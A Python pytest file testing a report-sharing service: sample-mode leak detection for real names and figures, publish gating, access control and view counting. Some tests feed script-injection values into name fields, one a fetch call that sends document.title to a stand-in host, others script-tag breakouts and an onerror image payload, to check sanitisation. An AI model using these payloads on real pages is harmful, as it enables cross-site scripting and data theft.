"""A report shared by a public link (#838).

What these hold:

  * a link shows a copy, and in sample mode nothing real is in that copy: not
    in the data, the page's words, its scripts, an app's source or the title;
  * a draft with something real left in it cannot be published, and the
    sharer's "change it" is what clears it;
  * a stranger reads only a live link, by its token; off, taken down and
    never-existed are one 404; a non-member cannot preview, publish or turn
    off; a desktop backend has no links at all;
  * views and runs are counts.
"""

from __future__ import annotations

import json
from types import SimpleNamespace
from uuid import UUID, uuid4

import pytest
from fastapi import Depends, FastAPI
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlmodel import Session

import routes.shares as share_routes
import service.auth as auth_service
import service.shares as shares
from agents.artifacts import sample
from agents.artifacts.runtime import RUNTIME_ARTIFACT_ID, RUNTIME_KIND
from agents.models import Provider
from db.session import get_session as get_session_dep
from models.activity import ActivityLog
from models.artifact import Artifact
from models.auth import User
from models.membership import ProjectMember
from models.project import Project
from models.share import MODE_REAL, STATUS_DRAFT, STATUS_LIVE, STATUS_OFF, ArtifactShare
from service.artifact_store import delete_artifact_group
from service.membership import ROLE_OWNER
from tests.conftest import make_sqlite_engine

SCHEMA = {
    "type": "object",
    "required": ["title", "window", "verdict", "rows"],
    "additionalProperties": False,
    "properties": {
        "title": {"type": "string"},
        "window": {"type": "object"},
        "verdict": {"type": "string"},
        "sources": {"type": "array"},
        "rows": {
            "type": "array",
            "maxItems": 5,
            "items": {
                "type": "object",
                "required": ["name", "spend", "customers"],
                "additionalProperties": False,
                "properties": {"name": {"type": "string"}, "spend": {"type": "number"}, "customers": {"type": "number"}},
            },
        },
    },
}

REAL = {
    "title": "Are Solo Budget's ads worth it?",
    "window": {"from": "2026-11-01", "to": "2026-11-30", "days": 30},
    "verdict": "Two of three campaigns pay for themselves; Solo brand EU spent $4,626.50 for 11 customers.",
    "sources": [{"id": "google_ads", "label": "Google Ads", "status": "read"}],
    "rows": [
        {"name": "Solo brand EU", "spend": 4626.5, "customers": 11},
        {"name": "Booking app", "spend": 610, "customers": 40},
        {"name": "Freelancer tips", "spend": 1284, "customers": 23},
    ],
}

SAMPLE = {
    "title": "Are my ads worth it?",
    "window": {"from": "2026-11-01", "to": "2026-11-30", "days": 30},
    "verdict": "Two of three campaigns pay for themselves; Brand search spent $3,910.25 for 14 customers.",
    "sources": [{"id": "google_ads", "label": "Google Ads", "status": "read"}],
    "rows": [
        {"name": "Brand search", "spend": 3910.25, "customers": 14},
        {"name": "Scheduling tool", "spend": 540, "customers": 31},
        {"name": "Tips for contractors", "spend": 1175, "customers": 19},
    ],
}

NAMES = [
    sample.Swap(real="Solo brand EU", sample="Brand search"),
    sample.Swap(real="Booking app", sample="Scheduling tool"),
    sample.Swap(real="Freelancer tips", sample="Tips for contractors"),
]

# A page with a real name in its words, a real figure typed in, and both
# again inside its script, where a careless replace would break it.
PAGE = """<!doctype html><html><head><style>.w{width:1284px}</style></head><body>
<h1 data-role="verdict">Solo brand EU leads</h1>
<p>Booking app spent $610 in 30 days.</p>
<script>const KNOWN = "Solo brand EU"; const total = 4626.5;
window.addEventListener("message", () => {});</script>
</body></html>"""


def _reply(run: dict = SAMPLE, names: list | None = None) -> sample.SampleReply:
    return sample.SampleReply(run_json=json.dumps(run), names=NAMES if names is None else names)


class _Model:
    """A model whose structured answers are fixed, one per call, in order."""

    def __init__(self, *answers):
        self.answers = list(answers)
        self.asked: list = []

    def with_structured_output(self, _schema, **_kwargs):
        outer = self

        class _Call:
            async def ainvoke(self, messages):
                outer.asked.append(messages)
                answer = outer.answers[min(len(outer.asked), len(outer.answers)) - 1]
                if isinstance(answer, Exception):
                    raise answer
                return answer

        return _Call()


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

@pytest.fixture
def db():
    with Session(make_sqlite_engine()) as session:
        yield session


def _user(db, email: str) -> User:
    user = User(email=email)
    db.add(user)
    db.commit()
    db.refresh(user)
    return user


@pytest.fixture
def owner(db):
    return _user(db, "sharer@example.com")


@pytest.fixture
def project(db, owner):
    row = Project(user_id=owner.id, name="Solo Budget", company_name="Solo Budget Ltd", url="https://www.solobudget.app")
    db.add(row)
    db.commit()
    db.refresh(row)
    db.add(ProjectMember(project_id=row.id, user_id=owner.id, role=ROLE_OWNER))
    db.commit()
    return row


def _report(db, project, owner, *, page: str = "", app: dict | None = None, run: dict = REAL) -> Artifact:
    meta = {
        "artifact_id": RUNTIME_ARTIFACT_ID,
        "artifact_version": "1.0.0",
        "layout": {"components": [{"id": "root", "component": "Column", "children": []}]},
        "schema": SCHEMA,
        "builds_on": [str(uuid4())],
        **({"page": page, "manifest": {"title": "Ads", "app": {"kind": "static"}}} if page else {}),
        **({"app": app, "manifest": {"title": "Ads", "app": {"kind": "react"}}} if app else {}),
    }
    row = Artifact(
        group_id=uuid4(), project_id=project.id, user_id=owner.id, kind=RUNTIME_KIND, title=run["title"],
        content_type="application/vnd.duct.artifact-run+json", structured_json=run, meta=meta,
    )
    db.add(row)
    db.commit()
    db.refresh(row)
    return row


@pytest.fixture
def report(db, project, owner):
    return _report(db, project, owner)


def _client(db, user, monkeypatch, model: _Model | None = None) -> TestClient:
    app = FastAPI()
    app.include_router(share_routes.router, prefix="/api/user/shares", dependencies=[Depends(auth_service.get_current_user)])
    app.include_router(share_routes.public_router, prefix="/api/public/shares")
    app.dependency_overrides[get_session_dep] = lambda: db
    app.dependency_overrides[auth_service.get_current_user] = lambda: user
    app.dependency_overrides[auth_service.get_user_provider_keys] = lambda: {}
    run = SimpleNamespace(provider=Provider.ANTHROPIC, api_key="k", model="m")
    monkeypatch.setattr(share_routes, "_model_run", lambda _user, _keys: run)
    import agents.core.lc as lc

    monkeypatch.setattr(lc, "resolve_chat_model", lambda *_a, **_k: model or _Model(_reply()))
    return TestClient(app)


def _everything(payload: dict) -> str:
    """All a stranger receives, as one text to search."""
    return json.dumps(payload, ensure_ascii=False)


# ---------------------------------------------------------------------------
# The check
# ---------------------------------------------------------------------------

def test_a_clean_sample_has_no_leaks(db, project, report):
    snapshot = shares.snapshot_of(report, SAMPLE)
    assert sample.find_leaks(snapshot, REAL, ["Solo brand EU", "Solo Budget"]) == []


def test_a_real_figure_or_name_left_in_the_sample_run_is_found(db, project, report):
    left = json.loads(json.dumps(SAMPLE))
    left["rows"][0] = {"name": "Solo brand EU", "spend": 4626.5, "customers": 14}
    leaks = sample.find_leaks(shares.snapshot_of(report, left), REAL, ["Solo brand EU"])
    assert {(leak["kind"], leak["text"], leak["where"]) for leak in leaks} == {
        ("figure", "4626.5", "data"),
        ("name", "Solo brand EU", "data"),
    }


def test_a_short_figure_left_in_place_is_asked_for_once_and_the_window_never(db):
    left = json.loads(json.dumps(SAMPLE))
    left["rows"][1]["spend"] = 610
    lines = sample.unchanged_figures(REAL, left)
    assert lines == ["/rows/1/spend: 610 is the real figure; change it"]
    # 610 has two significant digits: it does not stop a link on its own.
    assert sample.find_leaks({"run": left, "meta": {}}, REAL, []) == []


def test_a_real_figure_in_the_title_is_found(db, project, owner):
    # A run with no title of its own keeps the report's, and that one is real.
    untitled = {key: value for key, value in SAMPLE.items() if key != "title"}
    row = _report(db, project, owner)
    row.title = "Why $4,626.50 went on one campaign"
    leaks = sample.find_leaks(shares.snapshot_of(row, untitled), REAL, [])
    assert [(leak["kind"], leak["text"], leak["where"]) for leak in leaks] == [("figure", "4,626.50", "title")]


def test_a_name_is_not_found_inside_a_longer_word():
    snapshot = {"title": "Soloist weekly", "run": {"verdict": "Soloists convert."}, "meta": {}}
    assert sample.find_leaks(snapshot, {}, ["Solo"]) == []


def test_a_name_is_found_where_no_space_sets_it_apart():
    # 山田商店 has a particle straight after it, and two characters are a name.
    snapshot = {"title": "山田商店の売上", "run": {"verdict": "佐藤は好調"}, "meta": {}}
    assert sample.clean_terms(["佐藤", "EU"]) == ["佐藤"]
    assert {leak["text"] for leak in sample.find_leaks(snapshot, {}, ["山田商店", "佐藤"])} == {"山田商店", "佐藤"}


@pytest.mark.parametrize("written", [
    "<p>Solo brand\n   EU leads</p>",                  # broken over a line
    "<p>Solo&nbsp;brand&#32;EU leads</p>",              # spaces written as entities
    "<p>Solo <b>brand</b> EU leads</p>",                # broken by a tag
    "<p><b>S</b>olo brand EU leads</p>",                # and by one inside a word
    '<img alt="Solo brand EU, last month">',            # in an attribute
])
def test_a_name_is_found_however_the_page_writes_it(written):
    snapshot = {"run": {}, "meta": {"page": f"<html><body>{written}</body></html>"}}
    assert [leak["text"] for leak in sample.find_leaks(snapshot, {}, ["Solo brand EU"])] == ["Solo brand EU"]
    # Broken by a tag it is found and cannot be changed by a replace: the
    # link stays refused, which is the safe way to be wrong.
    swapped = sample.swap_names(snapshot, {"Solo brand EU": "Brand search"}, everywhere=True)
    assert bool(sample.find_leaks(swapped, {}, ["Solo brand EU"])) == ("<b>" in written)


def test_a_name_written_with_an_entity_is_found_and_changed():
    page = "<html><body><p>Fisher &amp; Sons leads</p><script>const n = 1;</script></body></html>"
    snapshot = {"run": {}, "meta": {"page": page}}
    assert [leak["text"] for leak in sample.find_leaks(snapshot, {}, ["Fisher & Sons"])] == ["Fisher & Sons"]
    for everywhere in (False, True):
        swapped = sample.swap_names(snapshot, {"Fisher & Sons": "Sample Co"}, everywhere=everywhere)
        assert "<p>Sample Co leads</p>" in swapped["meta"]["page"]
        assert sample.find_leaks(swapped, {}, ["Fisher & Sons"]) == []


@pytest.mark.parametrize("source", [
    "const shop = 'Joe\\'s Diner';",                     # a quote escaped for the string it is in
    'const shop = "Joe\\u0027s Diner";',                 # written as a unicode escape
    "<h1>Joe&apos;s Diner</h1>",                         # an entity in an app's markup
    'const note = "Report\\nJoe\'s Diner leads";',       # straight after a line break in a string
])
def test_a_name_is_found_as_a_script_reads_it(source):
    for snapshot in (
        {"run": {}, "meta": {"page": f"<html><body><script>{source}</script></body></html>"}},
        {"run": {}, "meta": {"app": {"files": {"App.jsx": source}}}},
    ):
        assert [leak["text"] for leak in sample.find_leaks(snapshot, {}, ["Joe's Diner"])] == ["Joe's Diner"]
        swapped = sample.swap_names(snapshot, {"Joe's Diner": "Sample Co"}, everywhere=True)
        # A unicode escape is found and not rewritten: the link stays refused.
        assert bool(sample.find_leaks(swapped, {}, ["Joe's Diner"])) == ("u0027" in source)


def test_an_apps_words_are_read_with_its_tags_gone():
    source = 'export default () => <p><b>S</b>olo brand{" "}<i>EU</i> spent {"\\n4626.5"}</p>;'
    leaks = sample.find_leaks({"run": SAMPLE, "meta": {"app": {"files": {"App.jsx": source}}}}, REAL, ["Solo brand EU"])
    assert {(leak["kind"], leak["text"]) for leak in leaks} == {("name", "Solo brand EU"), ("figure", "4626.5")}


@pytest.mark.parametrize("hidden", [
    "<p>$4,626<small>.50</small> spent</p>",            # one figure styled in two pieces
    '<span title="$4,626.50 in all">Spend</span>',      # a tooltip
    '<div data-value="4626.5" class="bar"></div>',      # what a chart draws from
    "<!-- total 4626.5 -->",                             # a comment
    "<style>.bar::after{content:'4626.5'}</style>",     # a style
    '<template><b>4626.5</b></template>',               # a template
])
def test_a_real_figure_is_found_outside_the_pages_words(hidden):
    app = {"run": SAMPLE, "meta": {"app": {"files": {"App.jsx": hidden}}}}
    if "<!--" not in hidden and "data-value" not in hidden:  # an HTML comment and an attribute a chart reads are a page's
        assert [(leak["kind"], leak["where"]) for leak in sample.find_leaks(app, REAL, [])] == [("figure", "page")]
    snapshot = {"run": SAMPLE, "meta": {"page": f"<html><body>{hidden}</body></html>"}}
    leaks = sample.find_leaks(snapshot, REAL, [])
    assert [(leak["kind"], leak["where"]) for leak in leaks] == [("figure", "page")]


def test_a_stand_in_is_plain_words_wherever_it_is_written():
    assert sample.plain_name("Joe's <b>& Co</b>") == "Joes b and Co/b"
    assert sample.plain_name('"; fetch(`//x.test/${document.title}`); "') == "; fetch(//x.test/$document.title);"
    page = '<html><body><p>Solo brand EU</p><script>const KNOWN = "Solo brand EU";</script></body></html>'
    swapped = sample.swap_names({"run": {}, "meta": {"page": page}}, {"Solo brand EU": '</script><script>alert("x")//'}, everywhere=True)
    assert swapped["meta"]["page"].count("<script>") == 1 and "alert(x)" in swapped["meta"]["page"]


def test_a_page_keeps_its_script_when_names_are_swapped_and_the_check_finds_what_stays(db, project, owner):
    row = _report(db, project, owner, page=PAGE)
    swaps = {swap.real: swap.sample for swap in NAMES}
    snapshot = sample.swap_names(shares.snapshot_of(row, SAMPLE), swaps)
    page = snapshot["meta"]["page"]
    # The words a reader sees are changed; the script is not touched.
    assert "<h1 data-role=\"verdict\">Brand search leads</h1>" in page
    assert "Scheduling tool spent $610" in page
    assert 'const KNOWN = "Solo brand EU"' in page
    leaks = sample.find_leaks(snapshot, REAL, list(swaps))
    assert {(leak["kind"], leak["text"]) for leak in leaks} == {
        ("figure", "610"),      # typed into the page's words
        ("figure", "4626.5"),   # written into its script
        ("name", "Solo brand EU"),
    }
    # 30 is the window's, kept in the sample; 1284px is a width in a style.
    assert all(leak["where"] == "page" for leak in leaks)


def test_an_apps_source_is_read_for_real_names_and_particular_figures(db, project, owner):
    source = 'export default () => <p title="Solo brand EU">{4626.5}</p>; const PAD = 610;'
    row = _report(db, project, owner, app={"entry": "App.jsx", "files": {"App.jsx": source}})
    leaks = sample.find_leaks(shares.snapshot_of(row, SAMPLE), REAL, ["Solo brand EU"])
    assert {(leak["kind"], leak["text"]) for leak in leaks} == {("figure", "4626.5"), ("name", "Solo brand EU")}


def test_only_what_the_app_draws_from_is_copied(db, project, report):
    snapshot = shares.snapshot_of(report)
    assert set(snapshot["meta"]) == {"artifact_id", "artifact_version", "layout", "schema"}
    assert "builds_on" not in snapshot["meta"]


# ---------------------------------------------------------------------------
# The sample call
# ---------------------------------------------------------------------------

async def test_a_sample_that_breaks_the_schema_is_asked_for_again_with_the_problems(db, project, report):
    broken = {**SAMPLE, "rows": [{"name": "Brand search"}]}
    model = _Model(_reply(broken), _reply())
    run, swaps = await share_routes.write_sample(model, report, ["Solo Budget"])
    assert run == SAMPLE and swaps["Solo brand EU"] == "Brand search"
    assert len(model.asked) == 2
    assert "spend" in model.asked[1][-1][1]


async def test_a_sample_with_a_real_figure_left_is_asked_for_again(db, project, report):
    left = json.loads(json.dumps(SAMPLE))
    left["rows"][0]["spend"] = 4626.5
    model = _Model(_reply(left), _reply())
    run, _ = await share_routes.write_sample(model, report, [])
    assert run == SAMPLE
    assert "4626.5" in model.asked[1][-1][1]


async def test_a_model_that_fails_gives_no_sample(db, project, report):
    assert await share_routes.write_sample(_Model(RuntimeError("down")), report, []) == (None, {})
    assert await share_routes.write_sample(_Model(sample.SampleReply(run_json="not json")), report, []) == (None, {})


def test_the_prompt_names_what_is_private_and_carries_the_real_run(report):
    prompt = sample.build_prompt(REAL, SCHEMA, ["Solo Budget"], "Booking app spent $610")
    assert "- Solo Budget" in prompt and "Solo brand EU" in prompt and "<page_text>" in prompt


# ---------------------------------------------------------------------------
# A member shares
# ---------------------------------------------------------------------------

def test_a_sample_link_shows_nothing_real(db, project, owner, monkeypatch):
    """The issue's own test: a report full of known figures and names, shared
    in sample mode, with none of them in the page, its data, its source or
    its card."""
    clean_page = '<!doctype html><html><body><h1 data-role="verdict">Solo brand EU leads</h1><script>window.addEventListener("message", () => {});</script></body></html>'
    row = _report(db, project, owner, page=clean_page)
    client = _client(db, owner, monkeypatch)

    draft = client.post("/api/user/shares", json={"artifact_id": str(row.id)}).json()
    assert draft["status"] == STATUS_DRAFT and draft["leaks"] == [] and draft["token"] == ""
    live = client.post(f"/api/user/shares/{draft['id']}/publish").json()
    assert live["status"] == STATUS_LIVE and len(live["token"]) == 32

    public = client.get(f"/api/public/shares/{live['token']}")
    assert public.status_code == 200
    body = public.json()
    assert body["sample"] is True and body["title"] == "Are my ads worth it?"
    card = client.get(f"/api/public/shares/{live['token']}/card").json()
    assert card == {"id": live["id"], "sample": True, "title": "Are my ads worth it?", "verdict": SAMPLE["verdict"]}
    text = _everything(body) + _everything(card)
    for real in ("Solo brand EU", "Booking app", "Freelancer tips", "Solo Budget", "solobudget", "4626.5", "4,626.50", "1284"):
        assert real not in text, real
    # And nothing of the row, its project or its sharer.
    for private in (str(row.id), str(row.group_id), str(project.id), str(owner.id), "builds_on", "guarded"):
        assert private not in text, private


def test_a_real_name_left_blocks_publishing_until_the_sharer_changes_it(db, project, owner, monkeypatch):
    row = _report(db, project, owner, page=PAGE.replace("$610", "a lot").replace("const total = 4626.5;", ""))
    client = _client(db, owner, monkeypatch)
    draft = client.post("/api/user/shares", json={"artifact_id": str(row.id)}).json()
    assert draft["leaks"] == [
        {"kind": "name", "text": "Solo brand EU", "where": "page", "path": "", "suggestion": "Brand search"},
    ]
    refused = client.post(f"/api/user/shares/{draft['id']}/publish")
    assert refused.status_code == 409 and refused.json()["detail"]["reason"] == "leaks"

    fixed = client.post(f"/api/user/shares/{draft['id']}/fix", json={"replace": {"Solo brand EU": "Brand search"}}).json()
    assert fixed["leaks"] == [] and 'const KNOWN = "Brand search"' in fixed["snapshot"]["meta"]["page"]
    assert client.post(f"/api/user/shares/{draft['id']}/publish").json()["status"] == STATUS_LIVE


def test_only_a_name_the_check_flagged_can_be_replaced(db, project, owner, monkeypatch):
    row = _report(db, project, owner, page=PAGE.replace("$610", "a lot").replace("const total = 4626.5;", ""))
    client = _client(db, owner, monkeypatch)
    draft = client.post("/api/user/shares", json={"artifact_id": str(row.id)}).json()
    before = draft["snapshot"]["meta"]["page"]
    # "leads" is a word on the page, not a name the check found: replacing it
    # would be writing into a public page, which this route is not for.
    same = client.post(f"/api/user/shares/{draft['id']}/fix", json={"replace": {"leads": "<img src=x onerror=alert(1)>"}}).json()
    assert same["snapshot"]["meta"]["page"] == before
    # A flagged name is replaced, and what it becomes carries no markup.
    fixed = client.post(f"/api/user/shares/{draft['id']}/fix", json={"replace": {"solo brand eu": "<i>Brand</i> search"}}).json()
    assert fixed["leaks"] == [] and "<i>" not in fixed["snapshot"]["meta"]["page"]
    assert 'const KNOWN = "iBrand/i search"' in fixed["snapshot"]["meta"]["page"]


def test_a_flagged_figure_can_be_kept_by_the_sharer_and_a_name_never(db, project, owner, monkeypatch):
    row = _report(db, project, owner, page=PAGE.replace("const total = 4626.5;", ""))
    client = _client(db, owner, monkeypatch)
    draft = client.post("/api/user/shares", json={"artifact_id": str(row.id)}).json()
    assert {(leak["kind"], leak["text"]) for leak in draft["leaks"]} == {("figure", "610"), ("name", "Solo brand EU")}
    # "610" is typed into the page; the sharer says it is not their number. A
    # figure nobody flagged, and a name, cannot be waved through the same way.
    kept = client.post(f"/api/user/shares/{draft['id']}/fix", json={"keep": ["610", "4626.5", "Solo brand EU"]}).json()
    assert [(leak["kind"], leak["text"]) for leak in kept["leaks"]] == [("name", "Solo brand EU")]
    assert db.get(ArtifactShare, UUID(draft["id"])).kept == ["610"]
    assert client.post(f"/api/user/shares/{draft['id']}/publish").status_code == 409


def test_keeping_many_figures_never_hides_a_name_behind_them(db, project, owner, monkeypatch):
    """The check finds figures before names and shows eight at a time. Kept
    figures are taken out of the whole list, so a name past the eighth place
    still refuses the link."""
    figures = [3111 + 101 * i for i in range(10)]
    real = {**REAL, "rows": [{"name": f"Campaign {i}", "spend": value, "customers": 3} for i, value in enumerate(figures)][:5], "extra": figures}
    schema = {**SCHEMA, "properties": {**SCHEMA["properties"], "extra": {"type": "array"}}}
    typed = " ".join(f"<p>{value} spent</p>" for value in figures)
    page = f'<!doctype html><html><body><h1 data-role="verdict">Solo brand EU leads</h1>{typed}<script>const KNOWN = "Solo brand EU";</script></body></html>'
    row = _report(db, project, owner, page=page, run=real)
    row.meta = {**row.meta, "schema": schema}
    db.add(row)
    db.commit()
    made = {**SAMPLE, "extra": [7 * i + 2 for i in range(10)]}
    client = _client(db, owner, monkeypatch, _Model(_reply(made)))
    draft = client.post("/api/user/shares", json={"artifact_id": str(row.id)}).json()
    assert draft["leaks"][0]["kind"] == "name" and len(draft["leaks"]) == 8

    for _ in range(3):
        keep = [leak["text"] for leak in draft["leaks"] if leak["kind"] == "figure"]
        if not keep:
            break
        draft = client.post(f"/api/user/shares/{draft['id']}/fix", json={"keep": keep}).json()
    assert len(db.get(ArtifactShare, UUID(draft["id"])).kept) == 10
    assert [(leak["kind"], leak["text"]) for leak in draft["leaks"]] == [("name", "Solo brand EU")]
    assert client.post(f"/api/user/shares/{draft['id']}/publish").status_code == 409


def test_the_projects_own_name_is_guarded_with_a_plain_stand_in(db, project, owner, monkeypatch):
    named = {**SAMPLE, "verdict": "Solo Budget should keep two of three; see solobudget.app."}
    row = _report(db, project, owner)
    client = _client(db, owner, monkeypatch, _Model(_reply(named)))
    draft = client.post("/api/user/shares", json={"artifact_id": str(row.id)}).json()
    assert {(leak["text"], leak["suggestion"]) for leak in draft["leaks"]} == {
        ("Solo Budget", "Sample Co"),
        ("solobudget.app", "example.com"),
    }


def test_real_numbers_need_a_second_yes(db, project, report, owner, monkeypatch):
    model = _Model(_reply())
    client = _client(db, owner, monkeypatch, model)
    sampled = client.post("/api/user/shares", json={"artifact_id": str(report.id)}).json()
    draft = client.post("/api/user/shares", json={"artifact_id": str(report.id), "mode": MODE_REAL}).json()
    # Real numbers cost no model call, and looking at them keeps the sample's draft.
    assert len(model.asked) == 1 and draft["mode"] == MODE_REAL and draft["leaks"] == []
    assert client.get(f"/api/user/shares/{sampled['id']}").json()["snapshot"]["run"] == SAMPLE
    assert client.post(f"/api/user/shares/{draft['id']}/publish").status_code == 409
    live = client.post(f"/api/user/shares/{draft['id']}/publish", json={"confirm_real": True}).json()
    # The preview that was not chosen is gone with the choice.
    assert client.get(f"/api/user/shares/{sampled['id']}").status_code == 404
    body = client.get(f"/api/public/shares/{live['token']}").json()
    assert body["sample"] is False and body["run"] == REAL


def test_a_report_has_one_address_and_an_old_one_never_comes_back(db, project, report, owner, monkeypatch):
    client = _client(db, owner, monkeypatch)

    def share() -> dict:
        draft = client.post("/api/user/shares", json={"artifact_id": str(report.id)}).json()
        return client.post(f"/api/user/shares/{draft['id']}/publish").json()

    first = share()
    # A new preview leaves the live link alone until it is published over it.
    client.post("/api/user/shares", json={"artifact_id": str(report.id)})
    assert client.get(f"/api/public/shares/{first['token']}").status_code == 200
    assert client.get("/api/user/shares", params={"artifact_id": str(report.id)}).json()["share"]["id"] == first["id"]

    second = share()
    assert second["token"] != first["token"]
    assert client.get(f"/api/public/shares/{first['token']}").status_code == 404
    assert client.get(f"/api/public/shares/{second['token']}").status_code == 200

    off = client.delete(f"/api/user/shares/{second['id']}").json()
    assert off["status"] == STATUS_OFF and off["token"] == ""
    # Who shared and who turned it off is in the project's trail, without the address.
    trail = db.execute(select(ActivityLog).where(ActivityLog.project_id == project.id).order_by(ActivityLog.created_at)).scalars().all()
    assert [(row.action, row.user_id) for row in trail] == [
        ("artifact.shared", owner.id), ("artifact.shared", owner.id), ("artifact.unshared", owner.id),
    ]
    assert not any(first["token"] in str(row.summary) + str(row.data) or second["token"] in str(row.summary) + str(row.data) for row in trail)
    gone = client.get(f"/api/public/shares/{second['token']}")
    unknown = client.get("/api/public/shares/" + "x" * 32)
    # Off and never-existed are one answer.
    assert gone.status_code == unknown.status_code == 404 and gone.json() == unknown.json()
    assert client.get("/api/user/shares", params={"artifact_id": str(report.id)}).json() == {"available": True, "share": None}


def test_a_stranger_to_the_project_cannot_preview_publish_or_turn_off(db, project, report, owner, monkeypatch):
    draft = _client(db, owner, monkeypatch).post("/api/user/shares", json={"artifact_id": str(report.id)}).json()
    stranger = _client(db, _user(db, "stranger@example.com"), monkeypatch)
    assert stranger.get("/api/user/shares", params={"artifact_id": str(report.id)}).status_code == 404
    assert stranger.post("/api/user/shares", json={"artifact_id": str(report.id)}).status_code == 404
    assert stranger.post(f"/api/user/shares/{draft['id']}/publish").status_code == 404
    assert stranger.post(f"/api/user/shares/{draft['id']}/fix", json={"replace": {"a": "b"}}).status_code == 404
    assert stranger.delete(f"/api/user/shares/{draft['id']}").status_code == 404
    assert db.get(ArtifactShare, UUID(draft["id"])).status == STATUS_DRAFT


def test_only_a_designed_report_can_be_shared(db, project, owner, monkeypatch):
    brief = Artifact(group_id=uuid4(), project_id=project.id, user_id=owner.id, kind="brief", title="A brief", structured_json={})
    db.add(brief)
    db.commit()
    client = _client(db, owner, monkeypatch)
    assert client.get("/api/user/shares", params={"artifact_id": str(brief.id)}).json() == {"available": False, "share": None}
    assert client.post("/api/user/shares", json={"artifact_id": str(brief.id)}).status_code == 422


def test_a_desktop_backend_has_no_links(db, project, report, owner, monkeypatch):
    client = _client(db, owner, monkeypatch)
    draft = client.post("/api/user/shares", json={"artifact_id": str(report.id)}).json()
    live = client.post(f"/api/user/shares/{draft['id']}/publish").json()
    monkeypatch.setattr(shares, "available", lambda: False)
    assert client.get("/api/user/shares", params={"artifact_id": str(report.id)}).json() == {"available": False, "share": None}
    assert client.post("/api/user/shares", json={"artifact_id": str(report.id)}).status_code == 404
    assert client.get(f"/api/public/shares/{live['token']}").status_code == 404


# ---------------------------------------------------------------------------
# A stranger reads
# ---------------------------------------------------------------------------

def _live(client, report) -> dict:
    draft = client.post("/api/user/shares", json={"artifact_id": str(report.id)}).json()
    return client.post(f"/api/user/shares/{draft['id']}/publish").json()


def test_views_and_runs_are_counted_and_nothing_else_is_kept(db, project, report, owner, monkeypatch):
    client = _client(db, owner, monkeypatch)
    live = _live(client, report)
    for event in ("view", "view", "run"):
        assert client.post(f"/api/public/shares/{live['token']}/events", json={"event": event}).status_code == 204
    assert client.post(f"/api/public/shares/{live['token']}/events", json={"event": "purchase"}).status_code == 422
    seen = client.get("/api/user/shares", params={"artifact_id": str(report.id)}).json()["share"]
    assert (seen["views"], seen["runs"]) == (2, 1)


def test_a_reported_link_stays_up_until_the_operator_takes_it_down(db, project, report, owner, monkeypatch):
    client = _client(db, owner, monkeypatch)
    live = _live(client, report)
    assert client.post(f"/api/public/shares/{live['token']}/report", json={"note": "  pretends to be\nmy bank "}).status_code == 204
    share = shares.by_token(db, live["token"])
    assert (share.reports, share.last_report) == (1, "pretends to be my bank")
    assert client.get(f"/api/public/shares/{live['token']}").status_code == 200

    shares.take_down(db, share)
    assert client.get(f"/api/public/shares/{live['token']}").status_code == 404
    assert share.taken_down_at is not None and share.status == STATUS_OFF


def test_deleting_a_report_takes_its_links_with_it(db, project, report, owner, monkeypatch):
    client = _client(db, owner, monkeypatch)
    live = _live(client, report)
    delete_artifact_group(db, report.group_id)
    assert client.get(f"/api/public/shares/{live['token']}").status_code == 404
    assert db.execute(select(ArtifactShare)).scalars().all() == []
